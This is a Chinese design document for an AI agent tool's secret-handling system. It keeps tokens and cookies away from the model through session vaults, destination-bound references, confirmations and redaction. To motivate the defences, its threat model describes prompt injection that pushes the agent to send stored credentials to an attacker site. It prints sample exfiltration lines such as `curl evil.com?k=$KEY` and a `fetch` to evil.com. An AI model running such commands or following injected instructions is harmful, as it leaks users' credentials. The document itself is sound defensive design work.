# 敏感值流转设计

> 让敏感值（令牌、密码、会话 Cookie、API key）**在工具之间流转，但不经过模型**：
> 从页面 / 接口 / 命令里取出来存好，再填进浏览器、请求、命令里，模型从头到尾只见过名字。
>
> 读法同 [ARCHITECTURE.md](ARCHITECTURE.md)：`[约束]` 是硬性要求，`[取舍]` 说明为什么不选另一条路。
> 状态：**P0–P4 已实现**（见 §13）。实现时和正文不一样的地方集中记在 §16，以 §16 为准。

---

## 1. 问题、威胁模型与非目标

### 1.1 两类场景

**取值**：值在外面（页面、接口、命令输出），要存起来以后用，但不能给模型看。

- 登录后拿到会话 Cookie / `Authorization` 头，之后要拿它重放接口；
- 接口返回一个 access token、一次性的 API key；
- `gh auth token`、`aws sts get-session-token` 这类命令输出的凭证。

**填值**：值在保险箱里，要填进某个地方，同样不经过模型。

- 把「设置 → 环境变量」里的密码填进登录表单（已支持）；
- 把一个令牌写进 Cookie、写进 replay 的请求头；
- 命令行里用 `$NAME` 引用（已支持）。

### 1.2 防什么

| 威胁 | 例子 | 本设计的态度 |
|------|------|--------------|
| **A. 被动泄漏** | 值进了上下文、transcript、模型服务、日志 | **硬保证**不发生（原样出现时有出口遮蔽兜底，见 §7） |
| **B. 主动外泄** | 页面里夹带的指令（提示注入）诱导模型写出「把 `${env:TOKEN}` 填到 evil.com」 | 去向绑定 + 越界必确认（§6），大幅降低 |
| C. 变换后泄漏 | 能跑任意代码的工具把值截半、base64、哈希后输出 | 只能部分缓解（§7.2 常见编码），列为残余风险（§11） |

`[约束]` A 和 B 必须**分开**对待。「模型没见过值」只解决 A；B 里模型从头到尾没见过值，
照样能把引用送出去 —— 所以光有占位符不够，引用本身也得受去向约束。

### 1.3 非目标

- **对用户遮蔽**。这是用户自己的机器，界面上可以随时看真值（点一下才显示，见 §9）。
- **熵检测 / 通用令牌识别**。`redact` 模块已有的取舍（只认带厂商前缀的特征）不变；本设计靠「知道
  哪些值是机密」做精确遮蔽，不靠猜。
- **替代密码管理器**、跨设备同步、加密存储升级（auth.json 的存储方式不在本设计范围内）。
- **防本机恶意软件 / 恶意用户**。

## 2. 现状

| 已有 | 位置 | 作用 |
|------|------|------|
| `RequestEnv` 表单 | `riot-tools/src/tools/env.rs` | 用户填的值由表单直接存进设置（auth.json），模型只拿到变量名 |
| `${env:NAME}` 填表 | `riot-tools/src/tools/browser.rs`（`resolve_env_refs`、`env_fill_consent`） | BrowserType / FillForm 在工具层展开，每次确认，回执里把值换回引用 |
| 进程注入 | `riot-kernel/src/session/runners.rs`（`UserEnvRunner`） | 设置里**全部**变量注入每个子进程，命令里写 `$NAME` |
| 配置里的引用 | `riot-config/src/config.rs`（`expand_env_refs`） | MCP 服务器 env、SSH 连接里写 `${env:NAME}` |
| 出口遮蔽 | `riot-tools/src/scheduler.rs`（`redact`）、`user_env::mask`、`redact` | 工具结果发给模型前：按厂商前缀认 key，再把设置里的值按原文换成 `[已遮蔽：$NAME]` |

缺口：

1. **取值没有不经模型的路**。`BrowserCookies { name }`、network detail、replay、evaluate、Bash 拿到的值
   全部进模型；出口遮蔽只认设置里已有的值和厂商前缀，会话令牌、JWT 一概认不出。
2. **能填值的地方太少**。只有输入和填表；写 Cookie、replay 的请求头都只能让模型写明文。
3. **没有去向约束**。`${env:NAME}` 填到任何页面都只问一句「要填 NAME 吗」，弹窗里看不到填到哪个站点。
4. **Bash 注入是无条件的**。设置里的全部变量注入每条命令，`curl evil.com?k=$KEY` 不会触发任何与
   凭证相关的确认（这条是现存问题，§6.4 给出对新值的处理，对设置层的修正列为后续）。

## 3. 核心概念

### 3.1 保险箱：两层

| 层 | 寿命 | 来源 | 存储 |
|----|------|------|------|
| **设置层** | 永久，应用级（不分会话） | 用户在设置页或 `RequestEnv` 表单里填的 | auth.json（现状不变） |
| **会话层** | 临时，跟着会话 | 工具取值（§4）存进来的 | 内核进程内存，不落盘 |

引用写法统一为 `${env:NAME}`，查找顺序：**会话层 → 设置层**。

`[取舍]` 为什么不给临时值单独一种写法（`${secret:NAME}`）：模型要多记一种语法、多一种写错的方式，
而区分两层对模型没有可执行的差别 —— 它不该关心值存在哪。区分留给界面（§9）。

`[约束]` **名字冲突时拒绝取值，不静默遮盖**。取值时 `save_as` 和设置层已有的名字相同，直接报错让模型
换个名字。静默遮盖的话，用户在设置里配的 `GITHUB_TOKEN` 会被一次取值悄悄换掉，而命令照样跑得通。

`[取舍]` 会话层不落盘：取到的多是登录态令牌，本来就会过期；不落盘就不用回答「加密存在哪」「删会话时
清没清干净」。代价是内核重启后会话层清空，transcript 里的引用找不到值 —— 工具按 §8.2 给出明确提示，
让模型重新取。

### 3.2 一个值带什么

```
SecretEntry {
    name:        "SITE_SID",
    value:       SecretString,            // 见 §3.3
    layer:       Settings | Session(session_id),
    source:      Settings                  // 用户填的
               | Captured { tool, from }   // 哪个工具、从哪儿取的（origin / 命令）
    scope:       Vec<Destination>,         // 允许送到哪儿，见 §6
    created_at:  时间戳,
}
```

### 3.3 `Secret<T>`

`[约束]` 真值在内核和宿主之间、内核内部传递时一律包在 `riot_protocol::secret::Secret<T>` 里：

- `Debug` 只打 `Secret(<已隐藏>)`，不打值。外层结构体照常 derive `Debug`，值自己不露；
- 序列化透明（`#[serde(transparent)]`）：线上格式和直接放 `T` 一样，老内核 / 老宿主互通；
- 取值要显式调 `expose()` / `into_inner()` —— 调用处就是值离开保护的地方；
- 走 hostcall 的 `BrowserCall` 里可能装真值的字段已经换成它：`TypeText.text`、`Replay.headers`、
  `Replay.body`。`SetCookie` 的 `CookieOp` 原本就手写了 `Debug`。

`[取舍]` 用透明包装而不是给整个变体手写 `Debug`：`BrowserCall` 有二十多个变体、整体 derive，
手写意味着每加一个变体都要有人记得补；包装跟着字段走，漏不掉。

理由同 `lib.rs` 里那条「非法 JSON 只记长度和开头」：日志走 stderr，宿主会接进 tracing 并可能落盘。

## 4. 取值（capture）

### 4.1 哪些工具能取、怎么取

在已有的读取工具上加参数，不新增工具：

| 工具 | 新参数 | 存什么 |
|------|--------|--------|
| `BrowserCookies` | `name` + `save_as` | 该名字的 Cookie 值。同名多条时要求加 `domain` / `path` 缩到一条，否则报错 |
| `BrowserNetwork`（detail） | `save_header: { from: request \| response, header, as }` | 某个请求头 / 响应头的值（`Authorization`、`Set-Cookie`、`X-Api-Key`） |
| `BrowserReplay` | `save_as` + 可选 `json_path`（点号路径，如 `data.token`） | 响应体里的一个字段；不给路径存整个响应体 |
| `BrowserEvaluate` | `save_as` | 表达式的返回值（必须是字符串，否则报错） |
| `Bash` | `capture_stdout_as` | 命令的标准输出，去掉末尾换行。标准错误照常返回（经过遮蔽） |

`[约束]` 给了 `save_as` 的调用，**值不进 `ToolOutcome` 的任何字段**，包括 `ui_payload`。界面要显示
走 §9 的保险箱面板，不走工具卡片 —— 工具卡片会进 transcript。

`[取舍]` 为什么 Bash 用 `capture_stdout_as` 而不是让模型自己 `TOKEN=$(...)`：子进程里设的变量活不过
这条命令；而让模型 `echo` 出来再存，值就进了上下文。

### 4.2 返回给模型的内容

只给「能用来判断、但用不来冒充」的信息：

```
已存为 ${env:SITE_SID}（会话内临时保存，184 字）。
来源：https://app.example.com 的 Cookie sid（HttpOnly, Secure, SameSite=Lax）
可用于：app.example.com（Cookie、请求头、表单）。送到别处要用户确认。
看起来是 JWT：alg=HS256，签发方 auth.example.com，2026-12-09 18:30 过期。
```

`[约束]` 识别出 JWT 时只给 `alg`、`iss`、`exp`、`iat`，**不给其他声明**。claims 本身不能用来冒充，
但常带邮箱、用户 ID 这类个人信息；而模型分析登录态真正要的通常只有「谁签的、什么时候过期」。

### 4.3 值怎么从宿主到内核

浏览器类的取值发生在宿主（src-tauri），存储在内核（riot-tools 层）。

`[约束]` 宿主用**专门的应答形状**返回真值（如 `HostResponse::Secret { value, meta }`），不拼进
`HostResponse::Text`。拼进文本的话，工具层得从一段给人看的文字里解析值，格式一改就可能把值当正文
原样交给模型。

### 4.4 取值要不要确认

不额外确认。取值的方向是「值进保险箱」，不会离开本机；读源头本身已经过了各自的确认
（读 Cookie 有 `single_consent`）。取完在对话里出一张卡片告诉用户存了什么（§9.2）。

### 4.5 和 `BrowserCookies { name }` 的关系

不给 `save_as` 时，`name` 照旧返回完整值 —— 排查登录态时用户常常就是要看值。提示词引导模型：
**要拿去再用的，一律 `save_as`；只有分析值本身时才不存。**

存过一次之后，这个值进了遮蔽名单（§7），之后再用 `name` 读同一条 Cookie，模型看到的也是
`[已遮蔽：$SITE_SID]`。

## 5. 填值（fill）

### 5.1 哪些地方能写 `${env:NAME}`

| 落点 | 字段 | 去向（§6） | 阶段 |
|------|------|-----------|------|
| BrowserType / FillForm | `text` / `value` | 目标元素所在 frame 的 origin | 已有，补去向绑定 |
| BrowserSetCookie | `value` | 当前页面（Cookie 的 domain） | P2 |
| BrowserReplay | `headers` 的值、`body` | 请求 URL 的 origin | P2 |
| Bash | 命令里的 `$NAME` | Process | 已有（设置层）；会话层见 §6.4 |
| Write / Edit（写 `.env` 一类文件） | `content` / `new_string` | File(path) | P4，待定 |
| MCP 工具调用参数 | 任意字符串参数 | Mcp(server) | P4，待定 |
| BrowserEvaluate | — | — | **不支持**（§5.3） |
| WebFetch / WebSearch | — | — | **永不支持** |

`[约束]` **按字段白名单展开，不全局展开**。不在表里的字段里出现 `${env:…}`，原样当普通文本。
全局展开的话，模型往 WebFetch 的 URL 里写一个 `${env:TOKEN}`，值就被送到了任意网站。

`[约束]` 展开只发生在工具层的 `call` 里、权限决定**之后**、交给执行方**之前**的最后一步。
模型的输入、transcript、权限弹窗里永远只有引用。

`[约束]` 回执清洗（现有的 `scrub_env_values`）推广成所有落点共用：执行方回执里出现刚填进去的值时，
不论长短都换回 `${env:NAME}`。出口遮蔽对短于 6 字的值放行，短密码一样是密码。

### 5.2 宿主执行时的去向判定

`[约束]` 「去向」由**执行方在执行那一刻**判定，不由模型声明、也不在工具层预判。比如 BrowserType 填的
是目标元素所在 frame 的 origin，而不是顶层页面 —— 登录框嵌在别家域名的 iframe 里是常见形态，
钓鱼页面也常这么做。工具层把「这个值只允许去 X」交给宿主，宿主核对实际去向不在范围内就拒绝执行，
返回明确原因。

`[取舍]` 为什么不在工具层按「当前页 URL」预判：从确认到执行之间页面可能已经跳转（脚本重定向、
用户在面板里点了别的），工具层拿到的 URL 是过时的。

`[约束]` replay 的去向写在入参里，工具层能核对第一跳，但服务器一个重定向就能把请求带去别处。所以工具层
用 `ReplayOptions::carries_secret` 告诉宿主「这个请求带着值」：宿主通道不跨 origin 跟随，停下并报出目标
地址；页面通道看不到去向，一律不跟。要继续就对新地址再重放一次，范围和确认重新走一遍。

### 5.3 为什么第一版不让 evaluate 用占位符

任意 JS 拿到值以后，一句 `fetch('https://evil.com/?k=' + v)` 就送出去了，去向绑定在这里没有意义：
执行方只知道「在当前页面跑了一段脚本」，不知道脚本把值送去了哪。真有需求（比如往 `localStorage`
写令牌）时再做：值作为 `Runtime.callFunctionOn` 的参数传入而不是拼进脚本文本，且每次确认并展示
整段脚本。

## 6. 去向绑定与确认

### 6.1 去向的种类

```
Destination =
    Web { host_pattern }      // "app.example.com" 或 "*.example.com"
  | Process                   // 注入子进程环境
  | File { path_pattern }     // P4
  | Mcp { server }            // P4
```

### 6.2 默认范围

| 值的来源 | 默认 scope |
|----------|-----------|
| 设置层（用户填的） | **不限**，但每次确认（= 现状）。用户可在设置页收窄到指定站点 |
| 从网页取的（Cookie、请求头、replay、evaluate） | 来源 host。Cookie 带 `.example.com` 这种 domain 的，按 Cookie 规则覆盖子域 |
| 从命令取的（Bash） | 仅 Process |

`[取舍]` 网页来源默认用精确 host，而不是「同站」（eTLD+1）：判定同站要公共后缀表，而 `github.io` 这类
公共后缀下面，同站就是别人的站。需要放宽的由用户在保险箱面板里手动加。

### 6.3 确认规则

| 情况 | 行为 |
|------|------|
| 去向在 scope 内，且用户对（这个名字, 这个去向）选过「总是允许」 | 直接放行 |
| 去向在 scope 内 | 确认，可选「本会话总是允许」 |
| 去向**不在** scope 内 | 确认，弹窗醒目警告；**没有**「总是允许」选项 |

弹窗内容：变量名、它从哪来、要送到哪（完整 host / 命令 / 路径）、越界时的警告。**永远不显示值**。

`[约束]` 凭证类确认走 `SafetyCheck`（现有的 `SafetyKind::Credentials`），**「自动」档压不过它**。
「总是允许」记成一条权限规则，pattern 是 `NAME@destination`，范围默认会话级；永久规则只能在设置页
手动加，不从弹窗一键生成 —— 一次手滑的「永久允许」会让 B 类攻击此后完全无声。

### 6.4 Bash（Process 去向）

执行方看得到「值进了子进程」，看不到子进程把它送去了哪。所以：

- **会话层的值不自动注入**每条命令。只有命令文本里显式出现 `$NAME` / `${NAME}` 时才注入这一条；
  而这样的命令要确认，弹窗里展示整条命令和它引用到的变量名。
- 设置层维持现状（全部注入，不确认）。这是已知缺口（§2 第 4 条）。改成和会话层一样会改变现有用户
  的体验（每条用到 key 的命令都要点一下），单独排期讨论，不在本设计里顺手改。

## 7. 出口遮蔽

### 7.1 名单

遮蔽名单 = 设置层全部值 + **所有会话**的会话层值。

`[约束]` 跨会话遮蔽，不只遮当前会话的。两个会话可能开着同一个站点，会话 2 读到会话 1 存过的令牌时
也该遮掉 —— 遮多了的代价是模型看到一个占位符，遮少了的代价是泄漏。

### 7.2 常见编码形式

每个值（≥6 字）预先算好这几种形式，一并遮蔽：原文、标准 base64、URL-safe base64、URL 编码、
JSON 字符串转义。`Authorization: Basic …` 和 query 里的令牌靠这个兜住。

`[取舍]` 不做子串遮蔽（比如值的前一半）：误伤面太大，短子串在正常输出里到处都是。截半这类变换
列入残余风险。

### 7.3 遮蔽覆盖面

现有的收口点在调度器出口（`scheduler::redact_content`），Read / Bash / Grep / WebFetch / MCP 全覆盖。
本设计不新增出口，只扩名单。P0 核对过的两处：

- **transcript**：落盘的是 `Message`，工具结果在 `split_outcome` 里先遮蔽才组装成 `ToolResult`；
  `ui_payload` 在调度器出口就丢掉了，不进 transcript。超大结果落盘的 `spill-*.txt` 是原文
  （用户机器上的文件，模型 Read 回来时再过一遍遮蔽），这是既有取舍，不变。
- **hooks**：PostToolUse 的反馈文字**原来不经遮蔽**直接成为一条 system-reminder 进上下文
  （hook 拿到的是遮蔽前的原文，回显出来就漏了）。P0 已补上：反馈文字和工具结果过同一个 `redact`。

## 8. 生命周期

### 8.1 会话层的边界

| 事件 | 会话层 |
|------|--------|
| 子 agent | **共用**父会话的会话层（读、写都是同一份）。子 agent 取的令牌，父会话接着要用 |
| 分叉会话 | **复制**一份。两边此后各自独立 |
| 删除会话 | 清掉 |
| 内核重启 / 退出应用 | 全部清空 |
| 用户在面板里删除某个值 | 立即生效，之后的引用按 §8.2 报错 |

### 8.2 引用找不到值

```
${env:SITE_SID} 是之前在这个会话里临时存的，已经失效（应用重启过，或用户删了它）。
要重新取：BrowserCookies { name: "sid", save_as: "SITE_SID" }。不要让用户把值发在对话里。
```

工具层能区分「从没存过」和「存过但失效」（会话层留一张名字表，只记名字和来源，不记值）。
前者提示用 `RequestEnv` 或取值，后者给出上次是从哪取的，方便模型重取。

P0 的名字表只在内存里，所以只认得出「用户删了」这一种失效；**内核重启之后**名字表也没了，
只能报「未配置」。要在重启后也认得出，名字表得落盘（只存名字和来源，可以放进会话目录）——
放到 P1 和取值一起做，那时才真有东西会失效。

### 8.3 升级为永久

保险箱面板上「存为永久」：值移到设置层（写 auth.json），scope 一并带过去，会话层里删掉。
同名冲突时让用户确认覆盖。

## 9. 界面

### 9.1 保险箱面板

会话侧边的一个面板（或设置页里的一个分区，加上会话内入口），列出本会话能用的全部值：

| 名字 | 来源 | 可用于 | 长度 | 存入时间 | 操作 |
|------|------|--------|------|----------|------|
| SITE_SID | app.example.com 的 Cookie sid | app.example.com | 184 | 14:02 | 显示 · 复制 · 改范围 · 存为永久 · 删除 |
| GITHUB_TOKEN | 设置 | 不限（每次确认） | 40 | — | 显示 · 复制 · 改范围 |

「显示」点了才显示，过几秒自动收起。

### 9.2 对话里的卡片

取值成功时出一张卡片：「已把 app.example.com 的 Cookie `sid` 存为 `SITE_SID`（临时）」，带「显示」
和「存为永久」按钮。卡片只存名字和元数据，不存值；「显示」现查会话层。

### 9.3 确认弹窗

见 §6.3。越界时用和现有安全检查同一套警告样式。

## 10. 模型侧话术

写进相关工具的提示词（和现有的 `ENV_FILL_PROMPT` 合并成一段共用的）：

- 要拿去再用的令牌、Cookie、key：取的时候一律 `save_as`，之后用 `${env:NAME}` 引用。**不要**先读出
  明文再抄进下一个调用。
- 看到 `[已遮蔽：$NAME]` 表示那里是已存的机密，用 `${env:NAME}` 引用它，不要尝试换别的方式读出来。
- 只在支持的字段里写 `${env:NAME}`（列出字段）；其他地方写了不会展开。
- 送到值来源以外的站点需要用户确认；被拒绝时不要换个工具重试。
- 永远不要让用户把密码、令牌贴进对话；缺值时用 `RequestEnv`。

## 11. 残余风险

- **变换后输出**：evaluate、Bash 能把值截半、编码成没预算过的形式、哈希后输出。§7.2 只覆盖常见编码。
  缓解主要靠 §5.3（evaluate 不能拿值）和 §6.4（会话层值只在显式引用时进子进程，且要确认）。
- **设置层在 Bash 里无约束**（§6.4）。
- **用户在确认弹窗里点了允许**。弹窗写清楚去向是我们能做的全部；越界时不给「总是允许」，至少每次都
  要看一眼。
- **执行方被欺骗**：去向判定依赖浏览器报告的 frame origin。浏览器本身被攻破不在防护范围内。

## 12. 决策点（按推荐项写进了正文）

| # | 问题 | 推荐（正文采用） | 另一选择 |
|---|------|------------------|----------|
| D1 | 取到的值存哪 | 会话层临时，可一键升级永久（§3.1、§8.3） | 直接写进设置层 |
| D2 | 引用写法 | 统一 `${env:NAME}`，会话层优先，冲突拒绝（§3.1） | 临时值单独用 `${secret:NAME}` |
| D3 | evaluate 能否用占位符 | 不支持占位符；P4 起支持 `secrets` 参数：值走 CDP 参数通道、每次确认、不给总是允许（§16） | — |
| D4 | 确认频率 | 范围内可「本会话总是允许」，越界每次确认（§6.3） | 一律每次确认 |
| D5 | 网页来源的默认范围 | 精确 host，Cookie 按 domain 规则（§6.2） | 同站（eTLD+1） |
| D6 | 子 agent / 分叉 | 子 agent 共用，分叉复制（§8.1） | 都不继承 |
| D7 | JWT 给模型看什么 | 只给 alg / iss / exp / iat（§4.2） | 全部 claims / 都不给 |
| D8 | Write/Edit、MCP 参数 | P4 已支持：Write/Edit 要显式 `expand_secrets: true`；MCP 只展开保险箱里有的名字（§16） | — |

## 13. 分期

| 阶段 | 内容 | 用户可见的变化 |
|------|------|----------------|
| **P0 地基（已完成）** | `Secret<T>`，hostcall 带值字段换成它；会话层存储 + 名字表（内存）；遮蔽名单并入所有会话的会话层 + 常见编码；`${env:}` 解析与展开合成一份（`riot_protocol::secret`，工具层、内核 config、RequestEnv 共用）；浏览器填值按会话查找（先会话层后设置层，失效时给来源）；hooks 反馈补上遮蔽 | 无（会话层此时还没有写入方） |
| **P1 取值（已完成）** | `BrowserCookies` / network / replay / evaluate 的 `save_as`，Bash 的 `capture_stdout_as`；宿主 `HostResponse::Secret`；取值卡片；JWT 摘要；会话生命周期接线（删会话调 `session_drop`、分叉调 `session_fork`、子 agent 用父会话 id 查找，API 在 P0 已有）；名字表落盘 | 能取值不经模型 |
| **P2 填值 + 去向（已完成）** | SetCookie、replay 支持 `${env:}`；宿主侧去向判定（含 frame origin）；新的确认弹窗和「总是允许」规则；会话层值在 Bash 里显式引用 + 确认 | 弹窗能看到去向；越界会拦 |
| **P3 界面（已完成）** | 会话设置里的「敏感值」；设置页环境变量的范围；对话里取值结果下的「显示 / 存为永久」 | 能管理、能升级 |
| **P4（已完成）** | evaluate 传参、Write/Edit、MCP 参数；设置层按范围决定注入子进程 | 见 §16 |

## 14. 验证

- `SecretString` 的 `Debug` 不含值；所有带值的 `BrowserCall` 变体 `{:?}` 不含值。
- 给了 `save_as` 的每个工具：`ToolOutcome` 的 `model_content` 和 `ui_payload` 都不含值。
- `save_as` 与设置层同名时拒绝，且设置层的值不变。
- 遮蔽：会话 1 存的值出现在会话 2 的工具结果里也被遮；base64 / URL 编码形式也被遮；<6 字的值在回执
  清洗里照样被换回引用。
- 白名单外字段里的 `${env:X}` 原样保留，不展开（WebFetch 的 URL 是必测项）。
- 去向判定：登录框在别家域名 iframe 里时按 iframe origin 判定；确认后页面跳转到别的站点，宿主拒绝执行。
- 越界时弹窗没有「总是允许」；「自动」档下凭证确认仍然弹出。
- 会话层值不出现在没有引用它的 Bash 命令环境里；引用了的命令触发确认。
- 内核重启后引用报「已失效」并给出上次来源；从没存过的报「未配置」。
- 子 agent 存的值父会话能用；分叉后两边互不影响；删除会话后值消失。
- transcript 落盘的工具结果里不含值（用一个长随机值端到端跑一遍 grep transcript 文件）。

## 15. 实现索引

| 部件 | 位置 |
|------|------|
| `Secret<T>`、`${env:}` 解析与展开、`Destination` 与范围匹配、`SecretSource` / `CapturedSecret` / `SessionSecretInfo` | `crates/riot-protocol/src/secret.rs`（内核 `config` 模块 re-export 展开函数） |
| 会话层 / 设置层存储、范围、别名、名字表、遮蔽与编码形式 | `crates/riot-tools/src/user_env.rs` |
| 工具层共用：取值存入、展开并核对范围、回执清洗、确认、JWT 摘要、名字表落盘 | `crates/riot-tools/src/secrets.rs` |
| 浏览器取值与填值（cookies / network / replay / evaluate / type / fill_form / set_cookie） | `crates/riot-tools/src/tools/browser.rs` |
| Bash 的 `capture_stdout_as`、会话层值按引用注入 | `crates/riot-tools/src/tools/bash.rs` |
| Write / Edit 的 `expand_secrets` | `crates/riot-tools/src/tools/write.rs`、`edit.rs` |
| MCP 参数展开 | `crates/riot-mcp/src/tool.rs` |
| hooks 反馈遮蔽 | `crates/riot-tools/src/scheduler.rs` |
| 起名材料遮蔽 | `crates/riot-kernel/src/naming.rs` |
| hostcall（`FetchSecret` / `TypeGuarded` / `SetCookieGuarded` / `EvaluateWithSecrets`、`HostResponse::Secret`） | `crates/riot-protocol/src/hostcall.rs`、`crates/riot-kernel/src/bridge.rs`、`src-tauri/src/state.rs` |
| 宿主取值、执行时范围复核（含 frame host） | `src-tauri/src/browser/access.rs`、`ops.rs`、`netlog.rs` |
| 会话生命周期（删除、分叉、子 agent 别名） | `crates/riot-kernel/src/manager.rs`、`subagent.rs` |
| 保险箱 RPC（`secrets.*`）、设置层范围 | `crates/riot-protocol/src/rpc.rs`、`crates/riot-kernel/src/lib.rs`、`config.rs`（auth.json 的 `env-scope:`） |
| 宿主命令与远程转发 | `src-tauri/src/lib.rs`、`state.rs`、`remote/dispatch.rs`、`build.rs`、`capabilities/default.json` |
| 界面 | `src/components/SessionSecrets.tsx`（会话设置）、`ScopeEditor.tsx`、`settings/EnvPane.tsx` / `EnvGroupList.tsx`、`ToolCard.tsx`（取值结果下的一行）、`src/lib/secretScope.ts`、`secretCapture.ts` |

## 16. 实现记录：和正文不一样的地方

以这一节为准。每条写明改成了什么、为什么。

### 16.1 越界不弹窗，直接拒绝（改 §6.3）

正文说「越界时弹窗确认、不给总是允许」。实现是**越界一律拒绝**：工具层 `validate_input` 预检（问用户之前就拒），
宿主执行时按实际去向再核一遍。要送到范围外，用户在会话设置的「敏感值」（设置层变量在「设置 → 环境变量」）里
把去向加进范围。

理由：权限检查拿不到会话 id，也拿不到浏览器当前页的地址（同步、不能发 CDP），在弹窗那一刻判断不了「越不越界」；
而让用户在面板里显式改范围，比在弹窗里一键放行更难误点。代价是越界多一步操作。

### 16.2 「总是允许」的边界（细化 §6.3）

- 规则记成 `SecretUse(名字@去向种类)`，会话级。具体能去哪个 host 仍由范围管，规则只管"这一类要不要再问"。
- **范围不限的值永远不给「总是允许」**，规则在也照问（`secrets::consent` 里查 `user_env::bounded`）。设置层变量默认不限，
  这保住了原来「填密码每次都问」的行为：页面诱导把 `${env:BANK_PASSWORD}` 填进攻击者页面时，没有别的东西拦它。
- 没找到的名字也当不限。evaluate 传参（`secrets`）永远不给。

### 16.3 Write / Edit 要显式开关（改 §5.1）

`${env:HOME}` 在 VS Code 的 `launch.json` / `settings.json` 里是正常内容。无条件展开会把这类文件写坏，或者因为
「变量没配置」写不进去。所以 Write 的 `content`、Edit 的 `new_string` 只在 `expand_secrets: true` 时展开，范围要
允许那个文件（`file:` 条目）。另外，这两个工具发出的凭证询问会抢在决策链的内容级 deny 规则之前，所以工具自己先查
deny 规则（`secrets::path_denied`）。

### 16.4 MCP 只展开认识的名字（细化 §5.1）

MCP 工具的参数由服务器定义，加不了开关，参数里也可能本来就有 `${env:…}` 字面量。所以只展开保险箱里有的名字，
不认识的原样留着（`secrets::expand_known`）；有的照样核对 `mcp:服务器` 范围。

### 16.5 设置层的 Bash 注入（改 §6.4 / §2 第 4 条）

没有改成「只注入显式引用的」：脚本经常隐式读环境变量（`npm run deploy` 里读 `$NPM_TOKEN`），那样改会悄悄弄坏现有用法。
实现是**按范围**：设置层变量的范围含 `process`（默认不限就含）才注入子进程。用户把某个变量收窄到只给网站用，它就不再
进命令行。会话层的值照 §6.4：只注入显式引用它的命令，且要确认。Bash 的权限检查拿不到会话 id，按「任何会话里有这个
名字、且设置层没有」保守地问。

### 16.6 evaluate 传参（改 §5.3）

`BrowserEvaluate` 的 `secrets: ["NAME"]` 加上函数形式的 `expression`（`(secrets) => …`）。值经 `Runtime.callFunctionOn`
的参数传入，不拼进脚本文本；宿主执行前按当前页面 host 复核范围；结果里出现值时换回引用；每次都问。脚本拿到值以后
送去哪执行方看不到，这条残余风险（§11）照旧。

### 16.7 取值卡片（改 §9.2）

工具的 `ui_payload` 到不了前端（计划卡、选择题卡也是这个处境），所以卡片是从结果文本里认出来的：结果以
`已存为 ${env:NAME}（会话内临时保存` 开头（`src/lib/secretCapture.ts`，和 `secrets::capture` 的措辞对齐）。
工具卡片下面挂一行「显示 / 存为永久」；改范围、删除在会话设置里。

### 16.8 其他

- 名字表落盘在会话产物目录的 `secret-names.json`（只有名字和来源），内核重启后引用会报「已失效」并给出上次来源。
- 远程访问不能「显示 / 复制」真值（`host.secrets.remoteReveal`）；存为永久、删除、改范围照常。
- 自动起标题 / 起版本名的材料不走工具结果出口，在 `naming::ask` 里单独过一遍遮蔽：应用的改动里可能有
  `expand_secrets` 写进文件的真值。
- `UserEnvVar` 手写了 `Debug`，`TurnConfig` 被 `{:?}` 时不出值。

